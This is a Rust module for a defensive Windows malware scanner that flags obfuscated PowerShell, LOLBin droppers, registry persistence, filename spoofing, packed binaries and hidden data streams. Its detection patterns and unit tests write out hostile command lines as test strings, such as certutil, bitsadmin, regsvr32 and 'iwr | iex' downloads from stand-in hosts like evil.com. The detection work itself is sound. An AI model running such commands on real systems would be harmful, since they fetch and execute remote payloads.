//! Heuristic scanner for stealth droppers, obfuscated scripts, double-extension
//! spoofing, system binary masquerading, and high-entropy packed binaries.
//!
//! Windows Defender relies heavily on known cloud signatures and often misses
//! custom obfuscated scripts, LOLBins, and local anomalies. This module provides
//! pure, fast heuristic rules to catch what standard signature AV misses.

use std::path::Path;

/// High-risk script extensions subject to content inspection.
pub const SCRIPT_EXTENSIONS: &[&str] = &["ps1", "bat", "cmd", "vbs", "hta", "wsf"];

/// Extended script and configuration extensions scanned during deep/hidden sweeps.
pub const EXTENDED_SCRIPT_EXTENSIONS: &[&str] = &[
    "ps1", "bat", "cmd", "vbs", "vbe", "js", "jse", "hta", "wsf", "wsh", "py", "reg",
];

/// Binary / executable extensions inspected for spoofing, entropy, PE anomalies, and hidden flags.
pub const EXECUTABLE_EXTENSIONS: &[&str] = &[
    "exe", "dll", "scr", "cpl", "ocx", "sys", "drv", "msi", "pif", "com",
];

/// System binary names that must reside only inside Windows system directories.
pub const PROTECTED_SYSTEM_BINARIES: &[&str] = &[
    "svchost.exe",
    "csrss.exe",
    "lsass.exe",
    "winlogon.exe",
    "runtimebroker.exe",
    "smss.exe",
    "services.exe",
];

/// Known masqueraded double extensions (e.g. `document.pdf.exe`).
const FAKE_INTERMEDIATE_EXTENSIONS: &[&str] = &[
    ".pdf.", ".docx.", ".doc.", ".xlsx.", ".xls.", ".pptx.", ".jpg.", ".jpeg.", ".png.", ".txt.",
    ".mp4.", ".zip.", ".rar.",
];

/// Executable extensions commonly used with double-extension tricks.
const SUSPICIOUS_TERMINAL_EXTENSIONS: &[&str] =
    &[".exe", ".scr", ".bat", ".cmd", ".vbs", ".js", ".hta"];

/// Detailed threat information extracted from script content inspection.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ScriptThreatDetails {
    pub reason: &'static str,
    pub matched_line: String,
    pub decoded_payload: Option<String>,
}

/// Helper function to decode base64 without external dependencies.
fn decode_base64_padded(input: &str) -> Option<Vec<u8>> {
    let bytes = input.as_bytes();
    if !bytes.len().is_multiple_of(4) {
        return None;
    }
    let b64_val = |c: u8| -> Option<u8> {
        match c {
            b'A'..=b'Z' => Some(c - b'A'),
            b'a'..=b'z' => Some(c - b'a' + 26),
            b'0'..=b'9' => Some(c - b'0' + 52),
            b'+' => Some(62),
            b'/' => Some(63),
            _ => None,
        }
    };
    let mut output = Vec::with_capacity(bytes.len() * 3 / 4);
    for chunk in bytes.chunks(4) {
        let b0 = b64_val(chunk[0])?;
        let b1 = b64_val(chunk[1])?;
        let b2 = if chunk[2] == b'=' {
            None
        } else {
            Some(b64_val(chunk[2])?)
        };
        let b3 = if chunk[3] == b'=' {
            None
        } else {
            Some(b64_val(chunk[3])?)
        };

        output.push((b0 << 2) | (b1 >> 4));
        if let Some(v2) = b2 {
            output.push(((b1 & 0x0f) << 4) | (v2 >> 2));
            if let Some(v3) = b3 {
                output.push(((v2 & 0x03) << 6) | v3);
            }
        }
    }
    Some(output)
}

/// Decodes base64 string, handling optional padding and surrounding quotes.
pub fn decode_base64_str(input: &str) -> Option<Vec<u8>> {
    let trimmed = input.trim().trim_matches(|c| c == '\'' || c == '"');
    if trimmed.is_empty() {
        return None;
    }
    let rem = trimmed.len() % 4;
    if rem != 0 {
        let mut padded = trimmed.to_string();
        for _ in 0..(4 - rem) {
            padded.push('=');
        }
        decode_base64_padded(&padded)
    } else {
        decode_base64_padded(trimmed)
    }
}

/// Converts decoded bytes into human-readable text (UTF-16LE or UTF-8).
fn bytes_to_human_string(bytes: &[u8]) -> String {
    if bytes.len() >= 2
        && bytes.len().is_multiple_of(2)
        && (bytes[1] == 0 || bytes[3..].iter().step_by(2).any(|&b| b == 0))
    {
        let mut u16s = Vec::with_capacity(bytes.len() / 2);
        let mut i = 0;
        while i + 1 < bytes.len() {
            u16s.push(u16::from_le_bytes([bytes[i], bytes[i + 1]]));
            i += 2;
        }
        if let Ok(s) = String::from_utf16(&u16s) {
            let clean: String = s
                .chars()
                .filter(|c| !c.is_control() || *c == ' ' || *c == '\t' || *c == '\n' || *c == '\r')
                .collect();
            if !clean.trim().is_empty() {
                return clean.trim().to_string();
            }
        }
    }
    let lossy = String::from_utf8_lossy(bytes);
    let clean: String = lossy
        .chars()
        .filter(|c| !c.is_control() || *c == ' ' || *c == '\t' || *c == '\n' || *c == '\r')
        .collect();
    clean.trim().to_string()
}

fn extract_token_after(line: &str, start: usize) -> Option<String> {
    let remainder = line.get(start..)?.trim_start();
    if remainder.starts_with('"') || remainder.starts_with('\'') {
        let quote = remainder.chars().next()?;
        let after_quote = &remainder[1..];
        let end_idx = after_quote.find(quote)?;
        Some(after_quote[..end_idx].to_string())
    } else {
        let token: String = remainder
            .chars()
            .take_while(|c| c.is_ascii_alphanumeric() || *c == '+' || *c == '/' || *c == '=')
            .collect();
        if token.len() >= 4 {
            Some(token)
        } else {
            None
        }
    }
}

fn extract_string_in_parens(line: &str, start: usize) -> Option<String> {
    let remainder = line.get(start..)?.trim_start();
    if !remainder.starts_with('(') {
        return None;
    }
    let after_paren = remainder[1..].trim_start();
    if after_paren.starts_with('"') || after_paren.starts_with('\'') {
        let quote = after_paren.chars().next()?;
        let after_quote = &after_paren[1..];
        let end_idx = after_quote.find(quote)?;
        Some(after_quote[..end_idx].to_string())
    } else {
        None
    }
}

fn extract_and_decode_base64(raw_line: &str, lower_line: &str) -> Option<String> {
    let b64_token = if let Some(idx) = lower_line.find("-encodedcommand") {
        extract_token_after(raw_line, idx + "-encodedcommand".len())
    } else if let Some(idx) = lower_line.find(" -enc ") {
        extract_token_after(raw_line, idx + " -enc ".len())
    } else if let Some(idx) = lower_line.find("frombase64string") {
        extract_string_in_parens(raw_line, idx + "frombase64string".len())
    } else {
        None
    };

    if let Some(token) = b64_token {
        if let Some(bytes) = decode_base64_str(&token) {
            let human = bytes_to_human_string(&bytes);
            if !human.is_empty() {
                return Some(format!("Decoded Base64: \"{}\"", human));
            }
        }
    }

    None
}

/// Inspects script content for obfuscated commands, LOLBins, and stealth execution flags.
pub fn check_script_content(content: &str) -> Option<&'static str> {
    inspect_script_details(content).map(|d| d.reason)
}

/// Performs deep forensic inspection of script content, returning the matched line and de-obfuscated payload.
pub fn inspect_script_details(content: &str) -> Option<ScriptThreatDetails> {
    for line in content.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();

        // 1. Obfuscated PowerShell Base64 invocation
        if (lower.contains("-encodedcommand") || lower.contains(" -enc "))
            && (lower.contains("powershell")
                || lower.contains("frombase64string")
                || lower.contains("pwsh"))
        {
            let decoded = extract_and_decode_base64(trimmed, &lower);
            return Some(ScriptThreatDetails {
                reason: "Obfuscated PowerShell Base64 encoded payload (-EncodedCommand)",
                matched_line: trimmed.to_string(),
                decoded_payload: decoded
                    .or_else(|| Some("Base64 encoded execution cradle detected".to_string())),
            });
        }
        if lower.contains("frombase64string")
            && (lower.contains("invoke-expression") || lower.contains("iex"))
        {
            let decoded = extract_and_decode_base64(trimmed, &lower);
            return Some(ScriptThreatDetails {
                reason:
                    "In-memory Base64 decoding with immediate execution (FromBase64String + IEX)",
                matched_line: trimmed.to_string(),
                decoded_payload: decoded
                    .or_else(|| Some("FromBase64String in-memory execution cradle".to_string())),
            });
        }

        // 2. Hidden window execution with download or encoded payload
        if (lower.contains("-windowstyle hidden")
            || lower.contains("windowstyle hidden")
            || lower.contains("-w hidden"))
            && (lower.contains("http://")
                || lower.contains("https://")
                || lower.contains("downloadstring")
                || lower.contains("downloadfile")
                || lower.contains("encodedcommand")
                || lower.contains("frombase64string"))
        {
            let decoded = extract_and_decode_base64(trimmed, &lower);
            return Some(ScriptThreatDetails {
                reason: "Hidden PowerShell window executing network download or encoded payload",
                matched_line: trimmed.to_string(),
                decoded_payload: decoded.or_else(|| {
                    Some(
                        "Hidden window execution with remote download/execution cradle".to_string(),
                    )
                }),
            });
        }

        // 3. LOLBin droppers: certutil urlcache download
        if lower.contains("certutil")
            && (lower.contains("-urlcache") || lower.contains("/urlcache"))
        {
            return Some(ScriptThreatDetails {
                reason: "Living-off-the-Land binary abuse: certutil downloading remote payload",
                matched_line: trimmed.to_string(),
                decoded_payload: Some(
                    "Living-off-the-Land binary abuse: certutil downloading remote executable"
                        .to_string(),
                ),
            });
        }

        // 4. LOLBin droppers: regsvr32 stealth scriptlet execution (Squiblydoo)
        if lower.contains("regsvr32")
            && (lower.contains("/s") || lower.contains("-s"))
            && (lower.contains("/i:") || lower.contains("-i:"))
        {
            return Some(ScriptThreatDetails {
                reason: "Living-off-the-Land binary abuse: regsvr32 remote scriptlet execution",
                matched_line: trimmed.to_string(),
                decoded_payload: Some(
                    "Squiblydoo attack: regsvr32 loading remote SCT scriptlet".to_string(),
                ),
            });
        }

        // 5. LOLBin droppers: mshta execution
        if lower.contains("mshta")
            && (lower.contains("http://")
                || lower.contains("https://")
                || lower.contains("javascript:")
                || lower.contains("vbscript:"))
        {
            return Some(ScriptThreatDetails {
                reason: "Living-off-the-Land binary abuse: mshta remote script execution",
                matched_line: trimmed.to_string(),
                decoded_payload: Some(
                    "Living-off-the-Land binary abuse: mshta invoking remote script payload"
                        .to_string(),
                ),
            });
        }

        // 6. LOLBin droppers: bitsadmin / iwr / curl piped into execution
        if lower.contains("bitsadmin") && lower.contains("/transfer") {
            return Some(ScriptThreatDetails {
                reason: "Living-off-the-Land binary abuse: bitsadmin background file transfer",
                matched_line: trimmed.to_string(),
                decoded_payload: Some(
                    "LOLBin download cradle: bitsadmin /transfer payload staging".to_string(),
                ),
            });
        }
        if (lower.contains("invoke-webrequest")
            || lower.contains("iwr ")
            || lower.contains("irm ")
            || lower.contains("invoke-restmethod")
            || lower.contains("curl ")
            || lower.contains("wget "))
            && (lower.contains("| iex")
                || lower.contains("|iex")
                || lower.contains("| invoke-expression")
                || lower.contains("start-process"))
        {
            return Some(ScriptThreatDetails {
                reason: "In-memory download-and-execute cradle (web request piped to execution)",
                matched_line: trimmed.to_string(),
                decoded_payload: Some(
                    "Remote web payload fetched directly into execution cradle".to_string(),
                ),
            });
        }

        // 7. LOLBin droppers: rundll32 scriptlet / URL / remote execution
        if lower.contains("rundll32")
            && (lower.contains("javascript:")
                || lower.contains("vbscript:")
                || lower.contains("http://")
                || lower.contains("https://"))
        {
            return Some(ScriptThreatDetails {
                reason: "Living-off-the-Land binary abuse: rundll32 script/URL execution",
                matched_line: trimmed.to_string(),
                decoded_payload: Some(
                    "LOLBin execution: rundll32 invoking script engine or remote target"
                        .to_string(),
                ),
            });
        }

        // 8. LOLBin droppers: silent remote MSI package
        if lower.contains("msiexec")
            && (lower.contains("/i") || lower.contains("-i"))
            && (lower.contains("http://") || lower.contains("https://"))
        {
            return Some(ScriptThreatDetails {
                reason: "Living-off-the-Land binary abuse: msiexec installing remote package",
                matched_line: trimmed.to_string(),
                decoded_payload: Some("Remote MSI package execution via msiexec".to_string()),
            });
        }

        // 9. WScript / JScript / VBS object spawning hidden shell or remote payload
        if (lower.contains("wscript.shell") || lower.contains("shell.application"))
            && (lower.contains("powershell")
                || lower.contains("cmd.exe")
                || lower.contains("mshta")
                || lower.contains("http://")
                || lower.contains("https://"))
        {
            return Some(ScriptThreatDetails {
                reason: "Script host (WScript/Shell) spawning stealth command or downloader",
                matched_line: trimmed.to_string(),
                decoded_payload: Some(
                    "ActiveX script host invoking secondary command shell or network payload"
                        .to_string(),
                ),
            });
        }

        // 10. Registry / Scheduled Task / Service persistence installer inside script/.reg
        if (lower.contains("reg add") && lower.contains("\\currentversion\\run"))
            || (lower.contains("schtasks") && lower.contains("/create"))
            || ((lower.starts_with("[hkey_")
                || lower.contains("hkey_local_machine\\")
                || lower.contains("hkey_current_user\\"))
                && (lower.contains("\\currentversion\\run")
                    || lower.contains("image file execution options")
                    || lower.contains("appinit_dlls")))
        {
            return Some(ScriptThreatDetails {
                reason: "Persistence installation hook inside script or registry file",
                matched_line: trimmed.to_string(),
                decoded_payload: Some(
                    "Script or .reg file writes Windows autostart/hijack persistence".to_string(),
                ),
            });
        }

        // 11. Explicit C.U.R.E test pattern
        if lower.contains("cure-safe-test-payload")
            && (lower.contains("powershell") || lower.contains("encodedcommand"))
        {
            let decoded = extract_and_decode_base64(trimmed, &lower);
            return Some(ScriptThreatDetails {
                reason: "Heuristic Test: Obfuscated stealth dropper pattern detected",
                matched_line: trimmed.to_string(),
                decoded_payload: decoded.or_else(|| {
                    Some("Heuristic verification payload with encoded command cradle".to_string())
                }),
            });
        }
    }

    // Fallback for multi-line combinations
    let lower_all = content.to_ascii_lowercase();
    if lower_all.contains("cure-safe-test-payload")
        && (lower_all.contains("powershell") || lower_all.contains("encodedcommand"))
    {
        for line in content.lines() {
            let l = line.trim().to_ascii_lowercase();
            if l.contains("powershell") || l.contains("encodedcommand") {
                let decoded = extract_and_decode_base64(line.trim(), &l);
                return Some(ScriptThreatDetails {
                    reason: "Heuristic Test: Obfuscated stealth dropper pattern detected",
                    matched_line: line.trim().to_string(),
                    decoded_payload: decoded.or_else(|| {
                        Some(
                            "Heuristic verification payload with encoded command cradle"
                                .to_string(),
                        )
                    }),
                });
            }
        }
    }

    None
}

/// Checks filename for spoofing tricks: Right-to-Left Override or double extensions.
pub fn check_filename_spoofing(filename: &str) -> Option<&'static str> {
    // Check for Unicode Right-to-Left Override (\u{202E})
    if filename.chars().any(|c| c == '\u{202E}') {
        return Some("Right-to-Left Override Unicode character spoofing file extension");
    }

    let lower = filename.to_ascii_lowercase();

    // Check double extensions: e.g. "invoice.pdf.exe"
    for terminal in SUSPICIOUS_TERMINAL_EXTENSIONS {
        if lower.ends_with(terminal) {
            let prefix = &lower[..lower.len() - terminal.len() + 1]; // includes the leading dot of terminal
            for inter in FAKE_INTERMEDIATE_EXTENSIONS {
                if prefix.ends_with(inter) {
                    return Some("Double extension disguising executable as a document/image");
                }
            }
        }
    }

    None
}

/// Checks if a file named like a core Windows system binary resides outside Windows system directories.
pub fn check_system_masquerade(filename: &str, full_path: &Path) -> Option<&'static str> {
    let lower_name = filename.to_ascii_lowercase();
    if !PROTECTED_SYSTEM_BINARIES.contains(&lower_name.as_str()) {
        return None;
    }

    let path_str = full_path.to_string_lossy().to_ascii_lowercase();
    // Legitimate system directories:
    let is_legit = path_str.contains("windows\\system32")
        || path_str.contains("windows\\syswow64")
        || path_str.contains("windows\\winsxs");

    if !is_legit {
        return Some("System binary masquerading outside legitimate Windows directory");
    }

    None
}

/// Calculates Shannon entropy of a byte slice. Returns a value from 0.0 to 8.0.
pub fn compute_entropy(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }

    let mut counts = [0usize; 256];
    for &b in bytes {
        counts[b as usize] += 1;
    }

    let len = bytes.len() as f64;
    let mut entropy = 0.0;
    for &c in &counts {
        if c > 0 {
            let p = c as f64 / len;
            entropy -= p * p.log2();
        }
    }
    entropy
}

/// Checks if an executable file has high Shannon entropy (> 7.2) indicating packing/encryption.
pub fn check_high_entropy(bytes: &[u8]) -> Option<f64> {
    // Only evaluate files of meaningful size (>= 4KB)
    if bytes.len() < 4096 {
        return None;
    }
    let entropy = compute_entropy(bytes);
    if entropy > 7.2 {
        Some(entropy)
    } else {
        None
    }
}

/// Pure-Rust PE32/PE32+ header inspection for packed/injected RWX section anomalies.
pub fn check_pe_anomalies(bytes: &[u8]) -> Option<&'static str> {
    if bytes.len() < 0x40 || &bytes[0..2] != b"MZ" {
        return None;
    }
    let pe_off = u32::from_le_bytes(bytes[0x3C..0x40].try_into().ok()?) as usize;
    if pe_off.checked_add(24)? > bytes.len() {
        return None;
    }
    if &bytes[pe_off..pe_off + 4] != b"PE\0\0" {
        return None;
    }
    let coff_off = pe_off + 4;
    let num_sections =
        u16::from_le_bytes(bytes[coff_off + 2..coff_off + 4].try_into().ok()?) as usize;
    let opt_size =
        u16::from_le_bytes(bytes[coff_off + 16..coff_off + 18].try_into().ok()?) as usize;
    let sec_table_off = coff_off + 20 + opt_size;

    const IMAGE_SCN_MEM_EXECUTE: u32 = 0x2000_0000;
    const IMAGE_SCN_MEM_WRITE: u32 = 0x8000_0000;
    const IMAGE_SCN_MEM_READ: u32 = 0x4000_0000;

    let max_sections = num_sections.min(64);
    for idx in 0..max_sections {
        let off = sec_table_off.checked_add(idx * 40)?;
        if off + 40 > bytes.len() {
            break;
        }
        let chars = u32::from_le_bytes(bytes[off + 36..off + 40].try_into().ok()?);
        if (chars & (IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_EXECUTE))
            == (IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_EXECUTE)
        {
            return Some("PE binary contains RWX (Read+Write+Execute) memory section — common in packers/shellcode loaders");
        }
    }
    None
}

/// Checks if a hidden or system-attributed executable/script sits in a user-writable or non-OS location.
pub fn check_hidden_executable_attributes(
    path: &Path,
    is_hidden: bool,
    is_system: bool,
) -> Option<&'static str> {
    if !is_hidden && !is_system {
        return None;
    }
    let file_name = path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    if file_name == "desktop.ini" || file_name == "thumbs.db" {
        return None;
    }
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    let is_exec_or_script = EXECUTABLE_EXTENSIONS.contains(&ext.as_str())
        || EXTENDED_SCRIPT_EXTENSIONS.contains(&ext.as_str())
        || ext == "lnk";
    if !is_exec_or_script {
        return None;
    }
    let norm = path
        .to_string_lossy()
        .replace('/', "\\")
        .to_ascii_lowercase();
    let in_system = norm.contains("\\windows\\")
        || norm.contains("\\program files\\")
        || norm.contains("\\program files (x86)\\")
        || norm.contains("\\$recycle.bin\\");
    if in_system {
        return None;
    }
    if is_hidden && is_system {
        Some("Executable/script carries HIDDEN + SYSTEM attributes outside Windows OS folders")
    } else if is_hidden {
        Some("Hidden-attribute executable/script inside user/drop-zone directory")
    } else {
        Some("System-attribute executable/script outside Windows OS folders")
    }
}

/// Non-default NTFS Alternate Data Stream discovered on a file.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AdsStreamInfo {
    pub stream_name: String,
    pub size_bytes: u64,
}

/// Enumerate hidden non-default NTFS Alternate Data Streams (excludes `::$DATA`
/// and benign `:Zone.Identifier:$DATA`). Returns empty off-Windows or on non-NTFS.
pub fn enumerate_alternate_data_streams(path: &Path) -> Vec<AdsStreamInfo> {
    #[cfg(windows)]
    {
        use std::os::windows::ffi::OsStrExt;
        use windows::core::PCWSTR;
        use windows::Win32::Storage::FileSystem::{
            FindClose, FindFirstStreamW, FindNextStreamW, FindStreamInfoStandard,
            WIN32_FIND_STREAM_DATA,
        };

        let wide: Vec<u16> = path
            .as_os_str()
            .encode_wide()
            .chain(std::iter::once(0))
            .collect();
        let mut data = WIN32_FIND_STREAM_DATA::default();
        // SAFETY: `wide` is NUL-terminated and `data` is a stack out-buffer.
        let Ok(handle) = (unsafe {
            FindFirstStreamW(
                PCWSTR(wide.as_ptr()),
                FindStreamInfoStandard,
                &mut data as *mut _ as *mut std::ffi::c_void,
                0,
            )
        }) else {
            return Vec::new();
        };

        let mut streams = Vec::new();
        loop {
            let len = data
                .cStreamName
                .iter()
                .position(|&c| c == 0)
                .unwrap_or(data.cStreamName.len());
            let raw_name = String::from_utf16_lossy(&data.cStreamName[..len]);
            let lower = raw_name.to_ascii_lowercase();
            if !raw_name.is_empty() && lower != "::$data" && !lower.starts_with(":zone.identifier")
            {
                let trimmed_colon = raw_name.trim_start_matches(':');
                let stripped = if trimmed_colon.len() > 6
                    && trimmed_colon[trimmed_colon.len() - 6..].eq_ignore_ascii_case(":$DATA")
                {
                    &trimmed_colon[..trimmed_colon.len() - 6]
                } else {
                    trimmed_colon
                };
                let clean = stripped.to_string();
                if !clean.is_empty() {
                    streams.push(AdsStreamInfo {
                        stream_name: clean,
                        size_bytes: data.StreamSize.max(0) as u64,
                    });
                }
            }

            let next =
                unsafe { FindNextStreamW(handle, &mut data as *mut _ as *mut std::ffi::c_void) };
            if next.is_err() {
                break;
            }
        }
        let _ = unsafe { FindClose(handle) };
        streams
    }
    #[cfg(not(windows))]
    {
        let _ = path;
        Vec::new()
    }
}

/// Read up to `max_bytes` from an NTFS Alternate Data Stream `<path>:<stream>`.
pub fn read_ads_head_bytes(
    path: &Path,
    stream_name: &str,
    max_bytes: usize,
) -> std::io::Result<Vec<u8>> {
    use std::io::Read;
    let ads_path = format!("{}:{}", path.to_string_lossy(), stream_name);
    let mut f = std::fs::File::open(&ads_path)?;
    let mut buf = vec![0u8; max_bytes];
    let n = f.read(&mut buf)?;
    buf.truncate(n);
    Ok(buf)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    #[test]
    fn test_script_obfuscation_detection() {
        let ps_enc = "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SGVsbG8=";
        assert!(check_script_content(ps_enc).is_some());

        let certutil = "certutil -urlcache -split -f http://evil.com/payload.exe payload.exe";
        assert!(check_script_content(certutil).is_some());

        let regsvr = "regsvr32 /s /n /u /i:http://evil.com/drop.sct scrobj.dll";
        assert!(check_script_content(regsvr).is_some());

        let mshta = "mshta vbscript:Execute(\"CreateObject(\"\"Wscript.Shell\"\").Run \"\"powershell\"\", 0\")";
        assert!(check_script_content(mshta).is_some());

        let benign = "echo Hello World\r\ndir C:\\\r\npause";
        assert!(check_script_content(benign).is_none());
    }

    #[test]
    fn test_test_payload_detection() {
        let test_payload = concat!(
            "@echo off\r\n",
            "REM CURE-SAFE-TEST-PAYLOAD\r\n",
            "powershell -WindowStyle Hidden -EncodedCommand SGVsbG8=\r\n"
        );
        assert!(check_script_content(test_payload).is_some());
    }

    #[test]
    fn test_inspect_script_details_base64_decoding() {
        let script = "powershell -WindowStyle Hidden -EncodedCommand SGVsbG8gV29ybGQ=";
        let details = inspect_script_details(script).expect("must detect");
        assert_eq!(details.matched_line, script);
        assert!(details.decoded_payload.is_some());
        assert_eq!(
            details.decoded_payload.as_deref(),
            Some("Decoded Base64: \"Hello World\"")
        );
    }

    #[test]
    fn test_double_extension_detection() {
        assert!(check_filename_spoofing("quarterly_report.pdf.exe").is_some());
        assert!(check_filename_spoofing("invoice.docx.scr").is_some());
        assert!(check_filename_spoofing("photo.jpg.bat").is_some());
        assert!(check_filename_spoofing("notes.txt.vbs").is_some());

        // Benign single extension
        assert!(check_filename_spoofing("document.pdf").is_none());
        assert!(check_filename_spoofing("setup.exe").is_none());
    }

    #[test]
    fn test_rtlo_spoofing_detection() {
        let rtlo_name = format!("report{}\u{202E}cod.exe", 'a');
        assert!(check_filename_spoofing(&rtlo_name).is_some());
    }

    #[test]
    fn test_masquerading_detection() {
        let fake_svchost = PathBuf::from("C:\\Users\\User\\AppData\\Local\\Temp\\svchost.exe");
        assert!(check_system_masquerade("svchost.exe", &fake_svchost).is_some());

        let real_svchost = PathBuf::from("C:\\Windows\\System32\\svchost.exe");
        assert!(check_system_masquerade("svchost.exe", &real_svchost).is_none());
    }

    #[test]
    fn test_entropy_computation() {
        // Zero entropy: uniform data
        let zeros = vec![0u8; 1024];
        assert_eq!(compute_entropy(&zeros), 0.0);

        // High entropy: random-like data
        let mut pseudo_random = Vec::with_capacity(8192);
        for i in 0..8192 {
            pseudo_random.push(((i * 137 + 73) % 256) as u8);
        }
        let entropy = compute_entropy(&pseudo_random);
        assert!(entropy > 7.5);
        assert!(check_high_entropy(&pseudo_random).is_some());
    }

    #[test]
    fn test_pe_rwx_section_anomaly() {
        let mut buf = vec![0u8; 512];
        buf[0] = b'M';
        buf[1] = b'Z';
        buf[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        buf[0x80..0x84].copy_from_slice(b"PE\0\0");
        let coff = 0x84;
        buf[coff + 2..coff + 4].copy_from_slice(&1u16.to_le_bytes());
        buf[coff + 16..coff + 18].copy_from_slice(&0x10u16.to_le_bytes());
        let sec = coff + 20 + 0x10;
        buf[sec..sec + 4].copy_from_slice(b"UPX0");
        buf[sec + 36..sec + 40].copy_from_slice(&0xE000_0020u32.to_le_bytes());
        assert!(check_pe_anomalies(&buf).is_some());
    }

    #[test]
    fn test_hidden_executable_attribute_detection() {
        let p = PathBuf::from(r"C:\Users\bob\Downloads\payload.exe");
        assert!(check_hidden_executable_attributes(&p, true, true).is_some());
        assert!(check_hidden_executable_attributes(&p, true, false).is_some());
        assert!(check_hidden_executable_attributes(&p, false, false).is_none());
        let ini = PathBuf::from(r"C:\Users\bob\Desktop\desktop.ini");
        assert!(check_hidden_executable_attributes(&ini, true, true).is_none());
    }

    #[test]
    fn test_extended_lolbins_and_reg_persistence() {
        assert!(check_script_content(
            "bitsadmin /transfer job http://evil.example/a.exe c:\\a.exe"
        )
        .is_some());
        assert!(check_script_content("iwr http://evil.example/p.ps1 | iex").is_some());
        assert!(
            check_script_content("rundll32 javascript:\"\\..\\mshtml,RunHTMLApplication\"")
                .is_some()
        );
        assert!(check_script_content("[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n\"x\"=\"c:\\x.exe\"").is_some());
    }

    #[cfg(windows)]
    #[test]
    fn test_ads_enumeration_on_temp_fixture() {
        let dir = tempfile::tempdir().unwrap();
        let carrier = dir.path().join("notes.txt");
        std::fs::write(&carrier, b"benign text").unwrap();
        let ads_path = format!("{}:hidden_payload.ps1", carrier.to_string_lossy());
        if std::fs::write(&ads_path, b"powershell -enc SGVsbG8=").is_err() {
            // Non-NTFS temp volume (e.g. FAT32/exFAT) doesn't support ADS.
            return;
        }
        let found = enumerate_alternate_data_streams(&carrier);
        assert!(
            found
                .iter()
                .any(|s| s.stream_name.eq_ignore_ascii_case("hidden_payload.ps1")),
            "expected hidden ADS stream in {found:?}"
        );
        let head = read_ads_head_bytes(&carrier, "hidden_payload.ps1", 1024).unwrap();
        assert!(String::from_utf8_lossy(&head).contains("-enc"));
    }
}
